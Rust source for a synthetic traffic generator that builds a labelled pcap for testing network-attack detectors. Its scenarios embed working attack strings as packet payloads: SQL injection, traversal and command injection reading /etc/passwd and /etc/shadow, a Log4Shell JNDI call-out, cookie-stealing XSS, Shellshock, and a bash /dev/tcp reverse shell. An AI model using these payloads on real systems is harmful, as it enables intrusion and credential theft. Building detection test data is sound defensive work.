//! Deterministic synthetic traffic generator.
//!
//! Produces a pcap containing realistic-looking background traffic plus a set
//! of labelled attack scenarios. It exists so the detectors can be tested end
//! to end and so the dashboard can be tried without capturing real traffic.

use crate::{dns, quic, tls};
use anyhow::Context;
use etherparse::PacketBuilder;
use pcap_file::pcap::{PcapPacket, PcapWriter};
use serde::Serialize;
use std::fs::File;
use std::io::BufWriter;
use std::net::{IpAddr, Ipv4Addr};
use std::path::Path;
use std::time::Duration;

#[derive(Debug, Clone)]
pub struct SynthOptions {
    pub seed: u64,
    /// Start time (Unix seconds).
    pub start: f64,
    /// Minutes of background traffic.
    pub minutes: u32,
    pub clients: u8,
    /// Include the attack scenarios (otherwise only benign traffic).
    pub attacks: bool,
}

impl Default for SynthOptions {
    fn default() -> Self {
        SynthOptions { seed: 0x1D5, start: 1_767_225_600.0, minutes: 40, clients: 10, attacks: true }
    }
}

impl SynthOptions {
    /// A quick capture for unit tests.
    pub fn small() -> Self {
        SynthOptions { minutes: 3, clients: 2, attacks: false, ..Default::default() }
    }
}

#[derive(Debug, Clone, Serialize)]
pub struct Scenario {
    pub name: &'static str,
    pub description: &'static str,
    pub start_minute: f64,
}

#[derive(Debug, Clone, Serialize)]
pub struct SynthSummary {
    pub packets: usize,
    pub duration_secs: f64,
    pub scenarios: Vec<Scenario>,
}

/// xorshift64* – deterministic and dependency-free.
struct Rng(u64);

impl Rng {
    fn next(&mut self) -> u64 {
        let mut x = self.0;
        x ^= x >> 12;
        x ^= x << 25;
        x ^= x >> 27;
        self.0 = x;
        x.wrapping_mul(0x2545_F491_4F6C_DD1D)
    }
    fn range(&mut self, lo: u64, hi: u64) -> u64 {
        lo + self.next() % (hi - lo).max(1)
    }
    fn f64(&mut self) -> f64 {
        (self.next() >> 11) as f64 / (1u64 << 53) as f64
    }
    fn port(&mut self) -> u16 {
        self.range(32768, 60999) as u16
    }
    fn pick<'a, T>(&mut self, items: &'a [T]) -> &'a T {
        &items[self.range(0, items.len() as u64) as usize]
    }
}

type Frame = (f64, Vec<u8>);

const MAC_A: [u8; 6] = [0x02, 0x00, 0x00, 0x00, 0x00, 0x01];
const MAC_B: [u8; 6] = [0x02, 0x00, 0x00, 0x00, 0x00, 0x02];

#[allow(clippy::too_many_arguments)]
fn tcp_frame(
    src: Ipv4Addr,
    sp: u16,
    dst: Ipv4Addr,
    dp: u16,
    seq: u32,
    ack: u32,
    flags: &str,
    payload: &[u8],
) -> Vec<u8> {
    let mut b = PacketBuilder::ethernet2(MAC_A, MAC_B).ipv4(src.octets(), dst.octets(), 64).tcp(sp, dp, seq, 64240);
    for c in flags.chars() {
        b = match c {
            'S' => b.syn(),
            'A' => b.ack(ack),
            'F' => b.fin(),
            'R' => b.rst(),
            'P' => b.psh(),
            'U' => b.urg(0),
            _ => b,
        };
    }
    let mut out = Vec::with_capacity(54 + payload.len());
    b.write(&mut out, payload).expect("build tcp frame");
    out
}

fn udp_frame(src: Ipv4Addr, sp: u16, dst: Ipv4Addr, dp: u16, payload: &[u8]) -> Vec<u8> {
    let mut out = Vec::with_capacity(42 + payload.len());
    PacketBuilder::ethernet2(MAC_A, MAC_B)
        .ipv4(src.octets(), dst.octets(), 64)
        .udp(sp, dp)
        .write(&mut out, payload)
        .expect("build udp frame");
    out
}

/// A TLS record of `n` bytes in all, with filler for its (encrypted) body.
fn tls_record(kind: u8, n: usize) -> Vec<u8> {
    let mut r = vec![0x17; n];
    let [hi, lo] = ((n - 5) as u16).to_be_bytes();
    r[..5].copy_from_slice(&[kind, 3, 3, hi, lo]);
    r
}

struct Gen {
    rng: Rng,
    frames: Vec<Frame>,
}

impl Gen {
    /// A complete TCP conversation: handshake, request, response, teardown.
    fn tcp_session(&mut self, t: f64, c: (Ipv4Addr, u16), s: (Ipv4Addr, u16), req: &[u8], resp_len: usize) -> f64 {
        let rtt = 0.01 + self.rng.f64() * 0.04;
        let (mut cseq, mut sseq) = (self.rng.next() as u32, self.rng.next() as u32);
        let mut t = t;
        self.frames.push((t, tcp_frame(c.0, c.1, s.0, s.1, cseq, 0, "S", b"")));
        t += rtt / 2.0;
        self.frames.push((t, tcp_frame(s.0, s.1, c.0, c.1, sseq, cseq + 1, "SA", b"")));
        cseq += 1;
        sseq += 1;
        t += rtt / 2.0;
        self.frames.push((t, tcp_frame(c.0, c.1, s.0, s.1, cseq, sseq, "A", b"")));
        if !req.is_empty() {
            for chunk in req.chunks(1400) {
                self.frames.push((t, tcp_frame(c.0, c.1, s.0, s.1, cseq, sseq, "PA", chunk)));
                cseq = cseq.wrapping_add(chunk.len() as u32);
                t += 0.0005;
            }
        }
        // A TLS server answers with a handshake record, then encrypted data.
        let reply = if tls::looks_like_handshake(req) {
            [tls_record(22, 127), tls_record(23, resp_len - 127)].concat()
        } else {
            vec![b'x'; resp_len]
        };
        t += rtt / 2.0;
        for body in reply.chunks(1400) {
            self.frames.push((t, tcp_frame(s.0, s.1, c.0, c.1, sseq, cseq, "PA", body)));
            sseq = sseq.wrapping_add(body.len() as u32);
            t += 0.0003;
        }
        t += rtt / 2.0;
        self.frames.push((t, tcp_frame(c.0, c.1, s.0, s.1, cseq, sseq, "FA", b"")));
        t += rtt / 2.0;
        self.frames.push((t, tcp_frame(s.0, s.1, c.0, c.1, sseq, cseq + 1, "FA", b"")));
        t += rtt / 2.0;
        self.frames.push((t, tcp_frame(c.0, c.1, s.0, s.1, cseq + 1, sseq + 1, "A", b"")));
        t
    }

    /// An HTTP/3 connection: the client's Initial packets (two when the
    /// ClientHello does not fit in one, like Chrome's), an undecryptable
    /// server Initial, then short-header packets each way. Draws no random
    /// numbers, so adding it does not shift the rest of the capture.
    fn quic_session(
        &mut self,
        t: f64,
        c: (Ipv4Addr, u16),
        s: (Ipv4Addr, u16),
        sni: &str,
        padding: usize,
        resp_len: usize,
    ) {
        let hello = tls::build_client_hello(Some(sni), &[b"h3"], padding)[5..].to_vec();
        let dcid: Vec<u8> = (0..8u8).map(|i| (c.1 >> (i % 2 * 8)) as u8 ^ i.wrapping_mul(37)).collect();
        let scid = [0x5c, c.0.octets()[3]];
        let split = hello.len().min(1_000);
        let mut t = t;
        let first = quic::crypto_frame(0, &hello[..split]);
        self.frames.push((
            t,
            udp_frame(c.0, c.1, s.0, s.1, &quic::build_client_initial(quic::VERSION_1, &dcid, &scid, 0, &first)),
        ));
        if split < hello.len() {
            let rest = quic::crypto_frame(split as u64, &hello[split..]);
            t += 0.0002;
            self.frames.push((
                t,
                udp_frame(c.0, c.1, s.0, s.1, &quic::build_client_initial(quic::VERSION_1, &dcid, &scid, 1, &rest)),
            ));
        }
        // The server's Initial is protected with server keys we cannot derive.
        t += 0.02;
        let mut server = quic::build_client_initial(quic::VERSION_1, &scid, &[0x5e; 8], 0, &[0x02, 0, 0, 0, 0]);
        let last = server.len() - 1;
        server[last] ^= 0xff;
        self.frames.push((t, udp_frame(s.0, s.1, c.0, c.1, &server)));
        let mut remaining = resp_len;
        while remaining > 0 {
            let n = remaining.min(1_200);
            t += 0.0003;
            let mut short = vec![0x40 | (n as u8 & 0x3f)];
            short.extend(vec![b'q'; n - 1]);
            self.frames.push((t, udp_frame(s.0, s.1, c.0, c.1, &short)));
            remaining -= n;
        }
        t += 0.01;
        self.frames.push((t, udp_frame(c.0, c.1, s.0, s.1, &[0x41; 40])));
    }

    fn dns_query(
        &mut self,
        t: f64,
        client: Ipv4Addr,
        resolver: Ipv4Addr,
        name: &str,
        qtype: u16,
        answer: Option<Ipv4Addr>,
    ) {
        let id = self.rng.next() as u16;
        let sp = self.rng.port();
        self.dns_exchange(t, (client, sp), resolver, id, name, qtype, answer);
    }

    /// A query and its response, answering with `answer` if given (else no
    /// records). Draws no random numbers.
    #[allow(clippy::too_many_arguments)]
    fn dns_exchange(
        &mut self,
        t: f64,
        client: (Ipv4Addr, u16),
        resolver: Ipv4Addr,
        id: u16,
        name: &str,
        qtype: u16,
        answer: Option<Ipv4Addr>,
    ) {
        let q = dns::build_query(id, name, qtype);
        self.frames.push((t, udp_frame(client.0, client.1, resolver, 53, &q)));
        let addrs: Vec<IpAddr> = answer.into_iter().map(IpAddr::V4).collect();
        let resp = dns::build_response(&q, None, &addrs, 300);
        self.frames.push((t + 0.004, udp_frame(resolver, 53, client.0, client.1, &resp)));
    }
}

const BENIGN_NAMES: [&str; 12] = [
    "www.example.com",
    "api.github.com",
    "fonts.gstatic.com",
    "updates.vendor.io",
    "mail.example.org",
    "cdn.jsdelivr.net",
    "time.apple.com",
    "login.microsoftonline.com",
    "news.ycombinator.com",
    "registry.npmjs.org",
    "static.example.net",
    "docs.rs",
];

/// Builds all frames, sorted by time.
pub fn generate(opts: &SynthOptions) -> (Vec<Frame>, SynthSummary) {
    let mut g = Gen { rng: Rng(opts.seed | 1), frames: Vec::new() };
    let t0 = opts.start;
    let resolver = Ipv4Addr::new(10, 0, 0, 2);
    let web = Ipv4Addr::new(10, 0, 0, 10);
    let ssh = Ipv4Addr::new(10, 0, 0, 11);
    let externals: Vec<Ipv4Addr> = (1..=30).map(|i| Ipv4Addr::new(93, 184, 216, i)).collect();
    let clients: Vec<Ipv4Addr> = (0..opts.clients).map(|i| Ipv4Addr::new(10, 0, 0, 20 + i)).collect();
    let mut scenarios = Vec::new();

    // ---- background: per client per minute, a few DNS lookups and HTTPS-like sessions.
    for minute in 0..opts.minutes {
        for &c in &clients {
            let sessions = g.rng.range(2, 5);
            for _ in 0..sessions {
                let t = t0 + f64::from(minute) * 60.0 + g.rng.f64() * 58.0;
                let name = *g.rng.pick(&BENIGN_NAMES);
                // Each name always resolves to the same address. The draw
                // that used to pick one is kept so the rest of the capture
                // does not shift.
                let dst = externals[name.bytes().map(usize::from).sum::<usize>() % externals.len()];
                g.dns_query(t, c, resolver, name, 1, Some(dst));
                let _ = g.rng.pick(&externals);
                let req_len = g.rng.range(200, 900) as usize;
                let resp_len = g.rng.range(1_000, 12_000) as usize;
                // A ClientHello naming the site (every other one padded past
                // one segment, like modern browsers), then encrypted data.
                let padding = if req_len.is_multiple_of(2) { 1_500 } else { 0 };
                let mut req = tls::build_client_hello(Some(name), &[b"h2", b"http/1.1"], padding);
                req.extend(tls_record(23, req_len));
                let sp = g.rng.port();
                if req_len.is_multiple_of(3) {
                    // About a third over HTTP/3 instead.
                    g.quic_session(t + 0.01, (c, sp), (dst, 443), name, padding, resp_len);
                } else {
                    g.tcp_session(t + 0.01, (c, sp), (dst, 443), &req, resp_len);
                }
            }
            // Occasional plain HTTP to the internal web server.
            if g.rng.range(0, 4) == 0 {
                let t = t0 + f64::from(minute) * 60.0 + g.rng.f64() * 58.0;
                let path = *g.rng.pick(&["/", "/index.html", "/static/app.js", "/api/status", "/images/logo.png"]);
                let req = format!("GET {path} HTTP/1.1\r\nHost: intranet.local\r\nUser-Agent: Mozilla/5.0 (Macintosh)\r\nAccept: */*\r\n\r\n");
                let sp = g.rng.port();
                g.tcp_session(t, (c, sp), (web, 80), req.as_bytes(), 2_000);
            }
        }
    }

    let minutes = f64::from(opts.minutes);
    let at = |m: f64| t0 + m * 60.0;
    if opts.attacks && opts.minutes >= 36 && opts.clients >= 8 {
        // 1. Beaconing C2: every 60s ± 0.5s for the whole capture.
        scenarios.push(Scenario {
            name: "beacon",
            description: "10.0.0.25 beacons to 185.220.101.45:443 (telemetry.cdn-sync.example) every ~60s",
            start_minute: 0.5,
        });
        let c2 = Ipv4Addr::new(185, 220, 101, 45);
        g.dns_exchange(
            at(0.5) - 0.05,
            (clients[5], 41_000),
            resolver,
            0xc2c2,
            "telemetry.cdn-sync.example",
            1,
            Some(c2),
        );
        let mut t = at(0.5);
        while t < at(minutes - 0.5) {
            let sp = g.rng.port();
            g.tcp_session(t, (clients[5], sp), (c2, 443), &[0x17; 180], 240);
            t += 60.0 + (g.rng.f64() - 0.5);
        }

        // 2. Vertical port scan + stealth scans.
        scenarios.push(Scenario {
            name: "portscan",
            description: "10.0.0.66 SYN-scans 300 ports on 10.0.0.10, plus NULL/FIN/XMAS probes",
            start_minute: 20.0,
        });
        let scanner = Ipv4Addr::new(10, 0, 0, 66);
        let sp = 54321;
        for (i, port) in (1..=300u16).enumerate() {
            let t = at(20.0) + i as f64 * 0.01;
            g.frames.push((t, tcp_frame(scanner, sp, web, port, 1000, 0, "S", b"")));
            let reply = if port == 80 || port == 22 { "SA" } else { "RA" };
            g.frames.push((t + 0.0005, tcp_frame(web, port, scanner, sp, 5000, 1001, reply, b"")));
        }
        let probe = Ipv4Addr::new(10, 0, 0, 12);
        for (i, flags) in ["", "F", "FPU"].iter().enumerate() {
            for port in [21u16, 22, 80, 443] {
                let t = at(20.5) + i as f64 + f64::from(port) * 0.001;
                g.frames.push((t, tcp_frame(scanner, 40000 + i as u16, probe, port, 7, 0, flags, b"")));
            }
        }

        // 3. SSH brute force from the internet.
        scenarios.push(Scenario {
            name: "ssh-bruteforce",
            description: "198.51.100.23 opens 40 SSH connections to 10.0.0.11 in 40s",
            start_minute: 22.0,
        });
        let attacker = Ipv4Addr::new(198, 51, 100, 23);
        for i in 0..40 {
            let sp = g.rng.port();
            g.tcp_session(at(22.0) + f64::from(i), (attacker, sp), (ssh, 22), b"SSH-2.0-libssh_0.9.6\r\n", 600);
        }

        // 4. Web application attacks.
        scenarios.push(Scenario {
            name: "web-attacks",
            description: "203.0.113.77 sends SQLi, traversal, Log4Shell and scanner requests to 10.0.0.10:80",
            start_minute: 24.0,
        });
        let web_attacker = Ipv4Addr::new(203, 0, 113, 77);
        let requests = [
            "GET /products.php?id=1%20UNION%20SELECT%20username,password%20FROM%20users-- HTTP/1.1\r\nHost: 10.0.0.10\r\nUser-Agent: sqlmap/1.7.2#stable (https://sqlmap.org)\r\n\r\n",
            "GET /download?file=../../../../etc/passwd HTTP/1.1\r\nHost: 10.0.0.10\r\nUser-Agent: Mozilla/5.0\r\n\r\n",
            "GET / HTTP/1.1\r\nHost: 10.0.0.10\r\nUser-Agent: ${jndi:ldap://203.0.113.77:1389/Exploit}\r\n\r\n",
            "GET /.env HTTP/1.1\r\nHost: 10.0.0.10\r\nUser-Agent: Nikto/2.5.0\r\n\r\n",
            "GET /search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E HTTP/1.1\r\nHost: 10.0.0.10\r\nUser-Agent: Mozilla/5.0\r\n\r\n",
            "GET /cgi-bin/status HTTP/1.1\r\nHost: 10.0.0.10\r\nUser-Agent: () { :; }; /bin/bash -c 'cat /etc/passwd'\r\n\r\n",
            "POST /ping.php HTTP/1.1\r\nHost: 10.0.0.10\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nip=127.0.0.1;cat%20/etc/shadow",
        ];
        for (i, r) in requests.iter().enumerate() {
            let sp = g.rng.port();
            g.tcp_session(at(24.0) + i as f64 * 3.0, (web_attacker, sp), (web, 80), r.as_bytes(), 512);
        }

        // 5. DNS tunnelling / exfiltration.
        scenarios.push(Scenario {
            name: "dns-tunnel",
            description: "10.0.0.23 sends 120 high-entropy TXT queries under t.exfil-tunnel.net",
            start_minute: 26.0,
        });
        const B32: &[u8] = b"abcdefghijklmnopqrstuvwxyz234567";
        for i in 0..120 {
            let label: String = (0..56).map(|_| B32[g.rng.range(0, 32) as usize] as char).collect();
            let name = format!("{label}.{i:x}.t.exfil-tunnel.net");
            g.dns_query(at(26.0) + f64::from(i) * 0.4, clients[3], resolver, &name, 16, None);
        }

        // 6. Reverse shell and crypto-miner traffic.
        scenarios.push(Scenario {
            name: "post-exploitation",
            description: "10.0.0.24 reverse shell to 203.0.113.99:4444; 10.0.0.28 talks Stratum to a mining pool, \
                          in clear and over TLS to xmr-eu1.nanopool.org",
            start_minute: 28.0,
        });
        let sp = g.rng.port();
        g.tcp_session(
            at(28.0),
            (clients[4], sp),
            (Ipv4Addr::new(203, 0, 113, 99), 4444),
            b"bash -i >& /dev/tcp/203.0.113.99/4444 0>&1\n",
            64,
        );
        let sp = g.rng.port();
        g.tcp_session(
            at(28.2),
            (clients[8], sp),
            (Ipv4Addr::new(45, 9, 148, 21), 3333),
            br#"{"id":1,"jsonrpc":"2.0","method":"mining.subscribe","params":["XMRig/6.21.0"]}"#,
            128,
        );
        // Fixed port: drawing another random one would shift every later scenario.
        let hello = tls::build_client_hello(Some("xmr-eu1.nanopool.org"), &[], 0);
        g.tcp_session(at(28.3), (clients[8], 47_001), (Ipv4Addr::new(51, 15, 58, 224), 443), &hello, 600);

        // 7. SYN flood with spoofed sources.
        scenarios.push(Scenario {
            name: "syn-flood",
            description: "3000 SYNs in 3s from spoofed sources to 10.0.0.10:80",
            start_minute: 30.0,
        });
        for i in 0..3000 {
            let src =
                Ipv4Addr::new(100, 64 + g.rng.range(0, 64) as u8, g.rng.range(0, 256) as u8, g.rng.range(1, 255) as u8);
            let sp = g.rng.port();
            g.frames.push((at(30.0) + f64::from(i) * 0.001, tcp_frame(src, sp, web, 80, 1, 0, "S", b"")));
        }

        // 8. Data exfiltration: a burst far above 10.0.0.27's learned baseline.
        scenarios.push(Scenario {
            name: "exfiltration",
            description: "10.0.0.27 uploads ~4 MB to 198.51.100.200 (volume anomaly)",
            start_minute: 33.0,
        });
        let sp = g.rng.port();
        let blob = vec![0x5Au8; 4_000_000];
        g.tcp_session(at(33.0), (clients[7], sp), (Ipv4Addr::new(198, 51, 100, 200), 443), &blob, 200);

        // 9. HTTP/3 to a Cloudflare quick tunnel, seen only in QUIC Initial packets.
        scenarios.push(Scenario {
            name: "quic-tunnel",
            description: "10.0.0.26 fetches from a *.trycloudflare.com tunnel over HTTP/3 (QUIC)",
            start_minute: 34.0,
        });
        g.quic_session(
            at(34.0),
            (clients[6], 51_234),
            (Ipv4Addr::new(104, 16, 230, 132), 443),
            "silver-river-forms-tide.trycloudflare.com",
            1_500,
            8_000,
        );
    }

    g.frames.sort_by(|a, b| a.0.total_cmp(&b.0));
    let duration = g.frames.last().map(|f| f.0 - t0).unwrap_or(0.0);
    let summary = SynthSummary { packets: g.frames.len(), duration_secs: duration, scenarios };
    (g.frames, summary)
}

/// Generates traffic and writes it as an Ethernet pcap file.
pub fn write_pcap(path: &Path, opts: &SynthOptions) -> anyhow::Result<SynthSummary> {
    let (frames, summary) = generate(opts);
    let file = File::create(path).with_context(|| format!("creating {}", path.display()))?;
    let mut w = PcapWriter::new(BufWriter::new(file))?;
    for (t, data) in &frames {
        let ts = Duration::from_secs_f64(*t);
        w.write_packet(&PcapPacket::new(ts, data.len() as u32, data)?)?;
    }
    Ok(summary)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn deterministic() {
        let (a, _) = generate(&SynthOptions::small());
        let (b, _) = generate(&SynthOptions::small());
        assert_eq!(a.len(), b.len());
        assert!(a.iter().zip(&b).all(|(x, y)| x == y));
    }

    #[test]
    fn full_scenario_set() {
        let (frames, summary) = generate(&SynthOptions::default());
        assert_eq!(summary.scenarios.len(), 9);
        assert!(frames.len() > 10_000);
        assert!(frames.windows(2).all(|w| w[0].0 <= w[1].0));
    }
}
